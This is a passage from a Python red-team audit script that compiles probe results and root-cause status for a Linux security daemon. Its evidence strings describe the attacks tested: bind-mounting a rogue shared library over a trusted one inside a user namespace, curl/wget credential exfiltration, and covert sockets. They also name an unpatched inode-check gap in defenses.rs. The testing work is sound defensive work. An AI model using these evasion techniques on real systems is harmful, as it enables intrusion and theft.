            f"hardlink_nlink2={r1a01['rej_hardlink']}, zero_ino={r1a01['rej_zero_ino']}, trav_rel={r1a01['rej_trav_rel']}, "
            f"trav_usr={r1a01['rej_trav_usr']}, 0o666={r1a01['rej_0666']}, 0o664={r1a01['rej_0664']}, symlink={r1a01['rej_symlink']}, "
            f"deleted={r1a01['rej_deleted']}, native_None={r1a01['rej_native_none']}."
        ),
    }

    r1a02 = rust_parsed["L5R5-1A-02"]
    h_desk = host_userns["desktop_bind"]
    def_1a02 = bool(r1a02["rej_live_host_bind"]) and bool(r1a02["rej_mismatch_ino"]) and bool(r1a02["rej_mismatch_dev"])
    all_results["L5R5-1A-02"] = {
        "defended": def_1a02,
        "passed": def_1a02,
        "root_cause_id": None if def_1a02 else "RC-25",
        "evidence": (
            f"Host Linux unprivileged CLONE_NEWUSER|CLONE_NEWNS bind-mount of 0o666 rogue .so (evil_ino={h_desk['evil_ino']}) over "
            f"0o644 nlink=1 desktop_dir/libhi_core.so (good_ino={h_desk['good_ino']}) emitted real /proc/<pid>/maps line "
            f"{h_desk['rx_lines'][:1]} (contains_deleted={h_desk['contains_deleted']}, user_ns_differs={h_desk['user_ns_differs']}); "
            f"compiled Rust maps_has_untrusted_exec_for(&maps, Some((desktop_dir, uid, true))) rejected: "
            f"live_host_bind={r1a02['rej_live_host_bind']}, docker_mismatched_ino(disk={r1a02['good_ino']} vs map={r1a02['evil_ino']})={r1a02['rej_mismatch_ino']}, "
            f"docker_mismatched_dev={r1a02['rej_mismatch_dev']} (defenses.rs:326-336 checks only map_inode!=0 and omits m.ino()==map_inode & m.dev()==map_dev!)."
        ),
    }

    r1a03 = rust_parsed["L5R5-1A-03"]
    h_usr = host_userns["usrlib_bind"]
    def_1a03 = bool(r1a03["rej_usrlib_bind"]) or bool(host_userns["defenses_checks_ns_user"])
    all_results["L5R5-1A-03"] = {
        "defended": def_1a03,
        "passed": def_1a03,
        "root_cause_id": None if def_1a03 else "RC-26",
        "evidence": (
            f"Host Linux unprivileged CLONE_NEWUSER|CLONE_NEWNS bind-mount of 0o666 constructor .so (ino={h_usr['ctor_so_ino']}) over "
            f"{h_usr['target_dso']} (host_ino={h_usr['host_dso_ino']}) ran constructor live ({h_usr['ctor_line']}) inside untouched "
            f"{h_usr['exe_link']} (exe_dev_ino_match={h_usr['exe_dev_ino_match']}, parent_ns={h_usr['parent_user_ns']} != child_ns={h_usr['child_user_ns']}), "
            f"emitting /proc/<pid>/maps line {h_usr['rx_lines'][:1]}; compiled Rust maps_has_untrusted_exec_for(&maps, None) rejected={r1a03['rej_usrlib_bind']} "
            f"and defenses.rs checks /proc/{{pid}}/ns/user={host_userns['defenses_checks_ns_user']}."
        ),
    }

    r1a04 = rust_parsed["L5R5-1A-04"]
    r_mir = rust_parsed["L5R5-1A-04-MIRAGE"]
    rc12_ok = r1a04["env_over_none"] and r1a04["env_vars_rej"] and r1a04["tracer_rej"] and r1a04["sym_chain_ok"]
    def_1a04 = rc12_ok and r1a04["rc01_ok"] and r_mir["rc02_ok"] and py_shared["rc03_ok"] and py_shared["rc11_ok"]
    all_results["L5R5-1A-04"] = {
        "defended": def_1a04,
        "passed": def_1a04,
        "root_cause_id": None if def_1a04 else "RC-12",
        "evidence": (
            f"RC-12 regressions: >64KiB env fail-closed={r1a04['env_over_none']}, 5 forbidden vars rej={r1a04['env_vars_rej']}, "
            f"TracerPid rej={r1a04['tracer_rej']}, 5-component symlink walk={r1a04['sym_chain_ok']}; "
            f"1A regressions: RC-01={r1a04['rc01_ok']}, RC-02={r_mir['rc02_ok']}, RC-03={py_shared['rc03_ok']}, RC-11={py_shared['rc11_ok']}."
        ),
    }

    r1a05 = rust_parsed["L5R5-1A-05"]
    pass_1a05 = (
        bool(kvm_1a_maps["loaded_all_4"])
        and bool(kvm_1a_maps["benign_inos_match"])
        and bool(r1a05["live_4_accepted"])
        and bool(r1a05["native_libffi_accepted"])
    )
    all_results["L5R5-1A-05"] = {
        "defended": pass_1a05,
        "passed": pass_1a05,
        "root_cause_id": None if pass_1a05 else "RC-20",
        "evidence": (
            f"KVM loaded all 4 0o644 nlink=1 desktop libs={kvm_1a_maps['loaded_all_4']} (inos_match_lstat={kvm_1a_maps['benign_inos_match']}); "
            f"Docker Rust live libc::dlopen mapped {r1a05['matched_4']}/4 libs & accepted={r1a05['live_4_accepted']}; "
            f"native /usr/bin/hearth-ctl + libc.so.6 + [vdso] + anonymous r-xp libffi trampoline under desktop_dir=None accepted={r1a05['native_libffi_accepted']}."
        ),
    }

    # Assemble Workstream 1C
    r1c01 = rust_parsed["L5R5-1C-01"]
    def_1c01 = bool(r1c01["rejected_by_rust"]) and bool(r1c01["py_returned_false"]) and (not bool(r1c01["py_returned_true"]))
    all_results["L5R5-1C-01"] = {
        "defended": def_1c01,
        "passed": def_1c01,
        "root_cause_id": None if def_1c01 else "RC-23",
        "evidence": (
            f"Live compiled Rust hearth_ipc::Listener::request_verified(|| Some(uid), is_verified_alerts_peer) "
            f"rejected unverified Python client={r1c01['rejected_by_rust']} (drop without recv -> ECONNRESET) -> "
            f"live Python hearth_mesh.send_wall_cue_ipc() returned False={r1c01['py_returned_false']} (True={r1c01['py_returned_true']})."
        ),
    }

    r1c02 = rust_parsed["L5R5-1C-02"]
    all_4_ok = all(kvm_1c_wire["ok_results"].values()) and len(kvm_1c_wire["frames"]) == 4
    neg_map = kvm_1c_wire["neg_results"]
    all_5_neg_false = all(v is False for v in neg_map.values()) and len(neg_map) == 5
    rust_4_acc = r1c02["acc_scr"] and r1c02["acc_hold"] and r1c02["acc_num"] and r1c02["acc_str"]
    rust_4_trig = r1c02["trig_scr"] and r1c02["trig_hold"] and r1c02["trig_num"] and r1c02["trig_str"] and r1c02["num_key_match"] and r1c02["str_ep_match"]
    def_1c02 = all_4_ok and all_5_neg_false and rust_4_acc and rust_4_trig
    all_results["L5R5-1C-02"] = {
        "defended": def_1c02,
        "passed": def_1c02,
        "root_cause_id": None if def_1c02 else "RC-23",
        "evidence": (
            f"KVM 6-case SEQPACKET matrix: 5 negative cases all False={all_5_neg_false} ({neg_map}), "
            f"4 clean b'ok' all True={all_4_ok} ({kvm_1c_wire['ok_results']}); compiled Rust Wall::apply_mesh_cue(): "
            f"4/4 accepted={rust_4_acc}, live triggers(scr={r1c02['trig_scr']}, hold={r1c02['trig_hold']}, "
            f"num={r1c02['trig_num']}, str_198.51.100.88:443={r1c02['trig_str']})."
        ),
    }

    r1c03 = rust_parsed["L5R5-1C-03"]
    def_1c03 = all("Sever" in r1c03[k] for k in ("curl_3m", "curl_10m", "wget_3m", "wget_10m")) and backup_test_ok
    all_results["L5R5-1C-03"] = {
        "defended": def_1c03,
        "passed": def_1c03,
        "root_cause_id": None if def_1c03 else "RC-15",
        "evidence": (
            f"Compiled hearth-wall Autonomous cred exfil: curl(3MiB)={r1c03['curl_3m']}, curl(10MiB)={r1c03['curl_10m']}, "
            f"wget(3MiB)={r1c03['wget_3m']}, wget(10MiB)={r1c03['wget_10m']}; upstream backup test={backup_test_ok}."
        ),
    }

    r1c04 = rust_parsed["L5R5-1C-04"]
    pass_1c04 = all(v == "None" for v in r1c04.values()) and len(r1c04) == 8
    all_results["L5R5-1C-04"] = {
        "defended": pass_1c04,
        "passed": pass_1c04,
        "root_cause_id": None if pass_1c04 else "RC-15",
        "evidence": f"Compiled hearth-wall 8 benign twins (curl/wget non-cred + rsync/firefox/ssh/openvpn/cargo/git): {r1c04} ({sum(1 for v in r1c04.values() if v != 'None')}/8 FP).",
    }

    # Assemble Workstream 1D
    r1d01 = rust_parsed["L5R5-1D-01"]
    rc16 = py_shared["rc16"]
    def_1d01 = (
        all(rc16["inst_acc"]) and all(rc16["inst_rej"])
        and all(rc16["guard_acc"]) and all(rc16["guard_rej"])
        and r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4
        and rc16["shell_496_ok"] and len(rc16["residual_hits"]) == 0
    )
    all_results["L5R5-1D-01"] = {
        "defended": def_1d01,
        "passed": def_1d01,
        "root_cause_id": None if def_1d01 else "RC-16",
        "evidence": (
            f"Boundary UIDs [60000..65533] vs [0,999,65534,65535]: installer.account()={sum(rc16['inst_acc'])}/6 & {sum(rc16['inst_rej'])}/4; "
            f"guard.CORE_UID={sum(rc16['guard_acc'])}/6 & {sum(rc16['guard_rej'])}/4; Rust ABI->Wall->Responses={r1d01['rust_acc']}/6 & {r1d01['rust_rej']}/4; "
            f"shell_496_ok={rc16['shell_496_ok']}; residual <60000 refs={len(rc16['residual_hits'])}."
        ),
    }

    r1d02 = rust_parsed["L5R5-1D-02"]
    sc11 = c11_shared["sensor_c11"]
    sf11 = c11_shared["self_c11"]
    storm_ok = (
        (not r1d02["loss_12"]) and (not r1d02["loss_90"])
        and all("Sever" in r1d02[k] for k in ("unver_12", "py_12", "curl_12", "unver_90", "py_90", "curl_90"))
    )
    bpf_ok = bool(sc11["ok"]) and (sf11["blocked"] == 7) and bool(sf11["pid1_ok"]) and bool(sf11["daemon_ok"]) and (r1d02["covert_hits"] == 3)
    def_1d02 = storm_ok and bpf_ok
    all_results["L5R5-1D-02"] = {
        "defended": def_1d02,
        "passed": def_1d02,
        "root_cause_id": None if def_1d02 else "RC-17",
        "evidence": (
            f"UidStorm(1000) attackers: loss_12={r1d02['loss_12']}, loss_90={r1d02['loss_90']}, "
            f"12-eq=({r1d02['unver_12']},{r1d02['py_12']},{r1d02['curl_12']}), 90-rot=({r1d02['unver_90']},{r1d02['py_90']},{r1d02['curl_90']}); "
            f"C11 sensor ok={bool(sc11['ok'])} (sat1_ino={sc11['sat1_ino']}, sens={sc11['sens']}/1024); "
            f"C11 self blocked={sf11['blocked']}/7 (pid1={bool(sf11['pid1_ok'])}, daemon={bool(sf11['daemon_ok'])}); "
            f"Rust covert AF_PACKET/AF_VSOCK/AF_XDP={r1d02['covert_hits']}/3."
        ),
    }

    r1d03 = rust_parsed["L5R5-1D-03"]
    all_12 = list(r1d03["b12"]) + list(r1d03["b90"])
    pass_1d03 = all(v == "None" for v in all_12)
    all_results["L5R5-1D-03"] = {
        "defended": pass_1d03,
        "passed": pass_1d03,
        "root_cause_id": None if pass_1d03 else "RC-17",
        "evidence": f"UidStorm(1000) 6 benign twins (rsync/borg/thunderbird/git/firefox/ssh): 12-eq={r1d03['b12']}, 90-rot={r1d03['b90']} ({sum(1 for v in all_12 if v != 'None')}/12 collateral alerts).",
    }

    # Authoritative status of ALL 24 prior root causes (RC-01..RC-24)
    prior_rc_status = {
        "RC-01": "CLOSED" if r1a04["rc01_ok"] else "OPEN",
        "RC-02": "CLOSED" if r_mir["rc02_ok"] else "OPEN",
        "RC-03": "CLOSED" if py_shared["rc03_ok"] else "OPEN",
        "RC-04": "CLOSED" if all_results["L5R5-1B-01"].get("rc04_ok") else "OPEN",
        "RC-05": "CLOSED" if (all_results["L5R5-1B-01"].get("rc05_ok") and all_results["L5R5-1B-02"]["passed"]) else "OPEN",
        "RC-06": "CLOSED" if (all_results["L5R5-1C-02"]["defended"] and all_results["L5R5-1C-03"]["defended"]) else "OPEN",
        "RC-07": "CLOSED" if (r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4) else "OPEN",
        "RC-08": "CLOSED" if (storm_ok and bool(sc11["ok"])) else "OPEN",
        "RC-09": "CLOSED" if bpf_ok else "OPEN",
        "RC-10": "CLOSED" if all_results["L5R5-1E-02"]["passed"] else "OPEN",
        "RC-11": "CLOSED" if py_shared["rc11_ok"] else "OPEN",
        "RC-12": "CLOSED" if rc12_ok else "OPEN",
        "RC-13": "CLOSED" if all_results["L5R5-1B-01"].get("cross_proc_ok") else "OPEN",
        "RC-14": "CLOSED" if all_results["L5R5-1C-02"]["defended"] else "OPEN",
        "RC-15": "CLOSED" if (all_results["L5R5-1C-03"]["defended"] and all_results["L5R5-1C-04"]["passed"]) else "OPEN",
        "RC-16": "CLOSED" if all_results["L5R5-1D-01"]["defended"] else "OPEN",
        "RC-17": "CLOSED" if (storm_ok and all_results["L5R5-1D-03"]["passed"]) else "OPEN",
        "RC-18": "CLOSED" if all_results["L5R5-1E-01"].get("rc18_ok") else "OPEN",
        "RC-19": "CLOSED" if (all_results["L5R5-1B-01"].get("cross_proc_ok") and all_results["L5R5-1B-01"].get("restart_dup_ok") and all_results["L5R5-1B-02"]["passed"]) else "OPEN",
        "RC-20": "CLOSED" if (all_results["L5R5-1A-01"]["defended"] and all_results["L5R5-1A-02"]["defended"] and all_results["L5R5-1A-05"]["passed"]) else "OPEN",
        "RC-21": "CLOSED" if all_results["L5R5-1E-01"].get("rc21_ok") else "OPEN",
        "RC-22": "CLOSED" if (all_results["L5R5-1C-01"]["defended"] and all_results["L5R5-1C-02"]["defended"]) else "OPEN",
        "RC-23": "CLOSED" if (all_results["L5R5-1C-01"]["defended"] and all_results["L5R5-1C-02"]["defended"]) else "OPEN",
        "RC-24": "CLOSED" if (all_results["L5R5-1A-01"]["defended"] and all_results["L5R5-1A-02"]["defended"]) else "OPEN",
    }

    probe_records: list[dict[str, Any]] = []
    probes_defended = 0
    probes_broken = 0
    bt_passed = 0
    bt_total = 0
    for p in probes:
        r = all_results[p["id"]]
        rec = {
            **p,
            "defended": bool(r["defended"]),
            "passed": bool(r["passed"]),
            "root_cause_id": r.get("root_cause_id"),
            "evidence": r["evidence"],
        }
        probe_records.append(rec)
        if p["probe_type"] == "benign_twin":
            bt_total += 1
            if rec["passed"]:
                bt_passed += 1
        if rec["defended"]:
            probes_defended += 1
        else:
            probes_broken += 1

    new_rcs = build_new_root_causes(all_results)
    all_24_closed = all(v == "CLOSED" for v in prior_rc_status.values())
    verdict = (
        "ACCEPT"
        if (all_24_closed and probes_broken == 0 and bt_passed == bt_total and overlap == 0 and len(new_rcs) == 0)
        else "REVISE"
    )

    report = {
        "round": "Law5-R5",
        "commit": AUDITED_COMMIT,
        "verdict": verdict,
        "prior_rc_status": prior_rc_status,
        "total_probes": len(probe_records),
        "probes_defended": probes_defended,
        "probes_broken": probes_broken,
        "benign_twins_passed": bt_passed,
        "benign_twins_total": bt_total,
        "sha256_overlap_with_prior_336": overlap,
        "probes": probe_records,
        "new_root_causes": new_rcs,
    }
    out_path = Path(args.output)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(f"\n[Law5-R5] Verdict: {verdict}")
    print(f"[Law5-R5] Prior RCs CLOSED: {sum(1 for v in prior_rc_status.values() if v == 'CLOSED')}/24 (OPEN: {[k for k, v in prior_rc_status.items() if v != 'CLOSED']})")
    print(f"[Law5-R5] Probes: {probes_defended}/{len(probe_records)} defended, {probes_broken} broken | Benign Twins: {bt_passed}/{bt_total}")
    print(f"[Law5-R5] SHA-256 overlap vs prior 336: {overlap}")
    print(f"[Law5-R5] New Root Causes: {[rc['id'] for rc in new_rcs]}")
    for rec in probe_records:
        mark = "PASS" if rec["defended"] else "BROKEN"
        print(f"  [{mark}] {rec['id']} ({rec['workstream']}, {rec['probe_type']}): {rec['evidence']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
